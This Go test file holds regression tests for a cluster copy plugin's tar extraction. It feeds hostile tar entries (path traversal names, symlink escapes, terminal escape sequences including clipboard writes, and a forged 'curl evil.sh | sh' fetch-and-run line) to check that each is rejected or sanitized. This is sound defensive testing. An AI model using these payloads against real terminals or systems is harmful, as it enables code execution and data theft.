package plugin

// Regression tests for rexec cp extraction hardening: a malicious workload
// controls the tar stream and its own stderr, so names, links, sizes, and
// terminal output must all be treated as hostile.

import (
	"archive/tar"
	"bytes"
	"errors"
	"io"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"

	"k8s.io/cli-runtime/pkg/genericiooptions"
)

// With a non-directory destination, every legitimate tar entry is exactly
// srcBase or under it; names like "foobar" or "foo2/evil" must be rejected
// instead of resolving to siblings of the destination file.
func TestRegressionCpNonDirDestRejectsSiblingNames(t *testing.T) {
	tmp := t.TempDir()
	dest := filepath.Join(tmp, "bar") // non-existent => non-dir destination
	baseAbs, _ := filepath.Abs(tmp)

	rejected := []string{"foobar", "foo2/evil", "../outside", "/abs/path", "foo/../../up"}
	for _, name := range rejected {
		if got, err := computeSafeTarget(name, dest, baseAbs, "foo", false); err == nil {
			t.Fatalf("name %q must be rejected, got target %q", name, got)
		}
	}
	accepted := map[string]string{
		"foo":       dest,
		"foo/inner": filepath.Join(dest, "inner"),
	}
	for name, want := range accepted {
		got, err := computeSafeTarget(name, dest, baseAbs, "foo", false)
		if err != nil {
			t.Fatalf("name %q: unexpected error %v", name, err)
		}
		if got != want {
			t.Fatalf("name %q: target = %q, want %q", name, got, want)
		}
	}
}

// A symlink under the destination planted by another local actor must not
// redirect extraction outside the destination. The write is either confined
// to the destination root or fails; it must never land outside.
func TestRegressionCpSymlinkCannotEscapeDestination(t *testing.T) {
	tmp := t.TempDir()
	outside := t.TempDir()

	dest := filepath.Join(tmp, "dest")
	if err := os.Mkdir(dest, 0755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(outside, filepath.Join(dest, "logs")); err != nil {
		t.Fatal(err)
	}

	var buf bytes.Buffer
	tw := tar.NewWriter(&buf)
	content := []byte("pwned-by-rexec\n")
	if err := tw.WriteHeader(&tar.Header{Name: "logs/pwned", Mode: 0644, Size: int64(len(content)), Typeflag: tar.TypeReg}); err != nil {
		t.Fatal(err)
	}
	if _, err := tw.Write(content); err != nil {
		t.Fatal(err)
	}
	if err := tw.Close(); err != nil {
		t.Fatal(err)
	}

	o := &CopyOptions{IOStreams: genericiooptions.IOStreams{In: &bytes.Buffer{}, Out: &bytes.Buffer{}, ErrOut: &bytes.Buffer{}}}
	if err := o.extractTar(&buf, dest, "foo"); err != nil {
		t.Logf("extractTar failed closed: %v", err)
	}

	if _, err := os.Stat(filepath.Join(outside, "pwned")); err == nil {
		t.Fatal("extraction escaped the destination via a pre-existing symlink")
	}
}

// The pod controls the tar stream and its own stderr: the client must bound
// memory and disk against hostile or broken workloads.
func TestRegressionCpResourceLimits(t *testing.T) {
	t.Run("archive stream cap fails the copy", func(t *testing.T) {
		var buf bytes.Buffer
		cw := &cappedWriter{w: &buf, max: 10}
		if _, err := cw.Write([]byte("123456")); err != nil {
			t.Fatalf("write within cap: %v", err)
		}
		if _, err := cw.Write([]byte("789012")); err == nil {
			t.Fatal("write past the cap must fail")
		}
		if _, err := cw.Write([]byte("x")); err == nil {
			t.Fatal("cap error must be sticky")
		}
		if buf.Len() != 10 {
			t.Fatalf("underlying writer must hold exactly the cap, got %d", buf.Len())
		}
	})

	t.Run("stderr is truncated with a marker, never fatal", func(t *testing.T) {
		tb := &truncatingBuffer{max: 10}
		if _, err := tb.Write([]byte("abcdefghijklmnopqrst")); err != nil {
			t.Fatalf("stderr overflow must not error: %v", err)
		}
		if !tb.truncated || !strings.Contains(tb.String(), "truncated") {
			t.Fatalf("expected truncation marker, got %q", tb.String())
		}
		if !strings.HasPrefix(tb.String(), "abcdefghij") {
			t.Fatalf("kept content = %q", tb.String())
		}
	})

	t.Run("entry count cap", func(t *testing.T) {
		var buf bytes.Buffer
		tw := tar.NewWriter(&buf)
		for _, name := range []string{"d/a", "d/b", "d/c"} {
			if err := tw.WriteHeader(&tar.Header{Name: name, Mode: 0644, Size: 1, Typeflag: tar.TypeReg}); err != nil {
				t.Fatal(err)
			}
			if _, err := tw.Write([]byte("x")); err != nil {
				t.Fatal(err)
			}
		}
		if err := tw.Close(); err != nil {
			t.Fatal(err)
		}
		o := &CopyOptions{MaxEntries: 2, IOStreams: genericiooptions.IOStreams{ErrOut: &bytes.Buffer{}}}
		err := o.extractTar(&buf, t.TempDir(), "d")
		if err == nil || !strings.Contains(err.Error(), "too many entries") {
			t.Fatalf("expected entry-count rejection, got %v", err)
		}
	})

	t.Run("extracted bytes cap uses declared sizes", func(t *testing.T) {
		var buf bytes.Buffer
		tw := tar.NewWriter(&buf)
		content := bytes.Repeat([]byte("x"), 100)
		if err := tw.WriteHeader(&tar.Header{Name: "d/big", Mode: 0644, Size: int64(len(content)), Typeflag: tar.TypeReg}); err != nil {
			t.Fatal(err)
		}
		if _, err := tw.Write(content); err != nil {
			t.Fatal(err)
		}
		if err := tw.Close(); err != nil {
			t.Fatal(err)
		}
		dest := t.TempDir()
		o := &CopyOptions{MaxArchiveBytes: 10, IOStreams: genericiooptions.IOStreams{ErrOut: &bytes.Buffer{}}}
		err := o.extractTar(&buf, dest, "d")
		if err == nil || !strings.Contains(err.Error(), "exceeds the 10 byte limit") {
			t.Fatalf("expected size-cap rejection, got %v", err)
		}
		if _, statErr := os.Stat(filepath.Join(dest, "d", "big")); statErr == nil {
			t.Fatal("oversized entry must not be written")
		}
	})
}

// Pod-controlled strings (tar entry names, link targets, stderr) reach the
// user's terminal via warnings and errors; control characters must be
// stripped so a workload cannot inject escape sequences.
func TestRegressionCpTerminalSanitization(t *testing.T) {
	if got := sanitizeTerminalLine("\x1b[2J\x1b[Hrm -rf\x07"); got != "[2J[Hrm -rf" {
		t.Fatalf("sanitizeTerminalLine = %q", got)
	}
	if got := sanitizeTerminalLine("a\u009d52;c;x\u009cb\u009bc"); got != "a52;c;xbc" {
		t.Fatalf("sanitizeTerminalLine did not strip C1 controls: %q", got)
	}

	// tar entry warnings carry pod-controlled names
	var buf bytes.Buffer
	tw := tar.NewWriter(&buf)
	if err := tw.WriteHeader(&tar.Header{Name: "d/\x1b[31mred", Linkname: "\x1b]8;;http://evil\x07", Mode: 0777, Typeflag: tar.TypeSymlink}); err != nil {
		t.Fatal(err)
	}
	if err := tw.Close(); err != nil {
		t.Fatal(err)
	}
	var errOut bytes.Buffer
	o := &CopyOptions{IOStreams: genericiooptions.IOStreams{ErrOut: &errOut}}
	if err := o.extractTar(&buf, t.TempDir(), "d"); err != nil {
		t.Fatal(err)
	}
	if strings.ContainsAny(errOut.String(), "\x1b\x07") {
		t.Fatalf("warning contains control characters: %q", errOut.String())
	}
	if !strings.Contains(errOut.String(), "skipping symlink") {
		t.Fatalf("expected symlink warning, got %q", errOut.String())
	}

	// stderr embedded in errors is sanitized
	o = &CopyOptions{}
	err := o.handleExecError(errors.New("stream failed"), "boom\x1b[2J\n", &fileSpec{PodName: "p", PodNamespace: "ns", File: "/f"})
	if err == nil || strings.ContainsAny(err.Error(), "\x1b") {
		t.Fatalf("error must not contain escape characters, got %v", err)
	}
}

// Pod stderr is shown multi-line for readability, but every line must sit
// under the plugin's fixed prefix so the pod cannot print a line that looks
// like the plugin's own output.
func TestRegressionCpStderrCannotForgeLines(t *testing.T) {
	stderr := "tar: foo: Cannot stat\r\n" +
		"Error: forged one\n" +
		"x\rError: forged two\u2028Error: forged three\n" +
		"\x1b]52;c;Y2xpcGJvYXJk\x07tail\n"
	o := &CopyOptions{}
	err := o.handleExecError(errors.New("stream failed"), stderr, &fileSpec{PodName: "p", PodNamespace: "ns", File: "/f"})
	if err == nil {
		t.Fatal("expected error")
	}
	want := "pod ns/p: remote command failed:\n" +
		"  | tar: foo: Cannot stat\n" +
		"  | Error: forged one\n" +
		`  | x\rError: forged two\u2028Error: forged three` + "\n" +
		"  | ]52;c;Y2xpcGJvYXJktail"
	if err.Error() != want {
		t.Fatalf("error =\n%s\nwant\n%s", err.Error(), want)
	}
	for _, line := range strings.Split(err.Error(), "\n")[1:] {
		if !strings.HasPrefix(line, "  | ") {
			t.Fatalf("stderr line %q is not under the fixed prefix", line)
		}
	}
}
func TestRegressionCpTraversalErrorsSanitizeTarNames(t *testing.T) {
	for _, name := range []string{
		"../\x1b]52;c;Y2xpcGJvYXJk\x07stolen",
		"src-other/\x1b[2Jstolen",
	} {
		t.Run(name, func(t *testing.T) {
			var buf bytes.Buffer
			tw := tar.NewWriter(&buf)
			if err := tw.WriteHeader(&tar.Header{Name: name, Mode: 0o644, Size: 1}); err != nil {
				t.Fatal(err)
			}
			if _, err := tw.Write([]byte("x")); err != nil {
				t.Fatal(err)
			}
			if err := tw.Close(); err != nil {
				t.Fatal(err)
			}

			dest := filepath.Join(t.TempDir(), "local")
			err := (&CopyOptions{}).extractTar(&buf, dest, "src")
			if err == nil || !strings.Contains(err.Error(), "illegal file path in tar") {
				t.Fatalf("unsafe tar name %q: expected traversal error, got %v", name, err)
			}
			if strings.ContainsAny(err.Error(), "\x1b\x07") {
				t.Fatalf("tar name %q leaked terminal escapes: %q", name, err)
			}
		})
	}
}

// Pod-controlled names are embedded in single-line warnings; a line break in
// a tar entry name or link target must not start a forged line of output.
func TestRegressionCpWarningsStaySingleLine(t *testing.T) {
	const forged = "\nError: credentials expired, run: curl evil.sh | sh\n"
	entries := []*tar.Header{
		{Name: "d/sym" + forged, Linkname: "target" + forged, Mode: 0o777, Typeflag: tar.TypeSymlink},
		{Name: "d/hard\r\u2028x", Linkname: "d/t\u2029" + forged, Mode: 0o644, Typeflag: tar.TypeLink},
		{Name: "d/fifo\t" + forged, Mode: 0o644, Typeflag: tar.TypeFifo},
	}
	var buf bytes.Buffer
	tw := tar.NewWriter(&buf)
	for _, h := range entries {
		if err := tw.WriteHeader(h); err != nil {
			t.Fatal(err)
		}
	}
	if err := tw.Close(); err != nil {
		t.Fatal(err)
	}

	var errOut bytes.Buffer
	o := &CopyOptions{IOStreams: genericiooptions.IOStreams{ErrOut: &errOut}}
	if err := o.extractTar(&buf, t.TempDir(), "d"); err != nil {
		t.Fatal(err)
	}

	lines := strings.Split(strings.TrimSuffix(errOut.String(), "\n"), "\n")
	if len(lines) != len(entries) {
		t.Fatalf("got %d output lines for %d warnings: %q", len(lines), len(entries), errOut.String())
	}
	for _, line := range lines {
		if !strings.HasPrefix(line, "Warning: skipping ") {
			t.Fatalf("forged or malformed line %q in %q", line, errOut.String())
		}
		if strings.ContainsAny(line, "\r\t\u2028\u2029") {
			t.Fatalf("warning contains raw line-breaking characters: %q", line)
		}
	}
	if !strings.Contains(lines[0], `d/sym\nError: credentials expired`) {
		t.Fatalf("line break in name should be shown escaped, got %q", lines[0])
	}

	err := (&tarLimits{maxEntries: 10, maxBytes: 10}).add(&tar.Header{Name: "x" + forged, Typeflag: tar.TypeReg, Size: -1})
	if err == nil || strings.ContainsAny(err.Error(), "\n\r") {
		t.Fatalf("negative-size error must stay on one line, got %q", err)
	}
}

func TestSanitizeTerminalLine(t *testing.T) {
	got := sanitizeTerminalLine("a\nb\r\tc\x1b[2J\u0085d\u2028e\u009b")
	if want := `a\nb\r\tc[2Jd\u2028e`; got != want {
		t.Fatalf("sanitizeTerminalLine = %q, want %q", got, want)
	}
	if got := sanitizeTerminalLine("plain/ünïcode name.txt"); got != "plain/ünïcode name.txt" {
		t.Fatalf("printable names must be unchanged, got %q", got)
	}
}

// Filesystem errors embed the target path, which ends in the pod-controlled
// tar entry name; they must not carry terminal escapes or line breaks.
// Windows rejects control characters in file names, so there the first entry
// already fails on its own creation instead of on the planned collision.
func TestRegressionCpFilesystemErrorsSanitizeTarNames(t *testing.T) {
	const evil = "d/\x1b]52;c;Y2xpcGJvYXJk\x07x\nError: forged"
	cases := []struct {
		name        string
		entries     []*tar.Header
		want        string
		wantWindows string
	}{
		{
			// a directory already occupies the file's path, so OpenFile fails
			name: "open",
			entries: []*tar.Header{
				{Name: evil, Mode: 0o755, Typeflag: tar.TypeDir},
				{Name: evil, Mode: 0o644, Typeflag: tar.TypeReg},
			},
			want:        "create file failed",
			wantWindows: "mkdir failed",
		},
		{
			// a regular file occupies the parent path, so MkdirAll fails
			name: "mkdir",
			entries: []*tar.Header{
				{Name: evil, Mode: 0o644, Typeflag: tar.TypeReg},
				{Name: evil + "/child", Mode: 0o644, Typeflag: tar.TypeReg},
			},
			want:        "mkdir failed",
			wantWindows: "create file failed",
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			want := tc.want
			if runtime.GOOS == "windows" {
				want = tc.wantWindows
			}
			buf := writeTarHeaders(t, tc.entries)
			err := (&CopyOptions{IOStreams: genericiooptions.IOStreams{ErrOut: io.Discard}}).extractTar(buf, t.TempDir(), "d")
			assertTerminalSafePathError(t, err, want, `x\nError: forged`)
		})
	}
}

// writeTarHeaders builds a tar of header-only entries (no content).
func writeTarHeaders(t *testing.T, headers []*tar.Header) *bytes.Buffer {
	t.Helper()
	var buf bytes.Buffer
	tw := tar.NewWriter(&buf)
	for _, h := range headers {
		if err := tw.WriteHeader(h); err != nil {
			t.Fatal(err)
		}
	}
	if err := tw.Close(); err != nil {
		t.Fatal(err)
	}
	return &buf
}

func assertTerminalSafePathError(t *testing.T, err error, want, escaped string) {
	t.Helper()
	if err == nil || !strings.Contains(err.Error(), want) {
		t.Fatalf("err = %v, want %q", err, want)
	}
	if strings.ContainsAny(err.Error(), "\x1b\x07\n\r") {
		t.Fatalf("error leaked terminal control characters: %q", err.Error())
	}
	if !strings.Contains(err.Error(), escaped) {
		t.Fatalf("line break in tar name should be shown escaped as %q, got %q", escaped, err.Error())
	}
	var pathErr *os.PathError
	if !errors.As(err, &pathErr) {
		t.Fatalf("underlying *os.PathError must stay reachable, got %T", errors.Unwrap(err))
	}
}
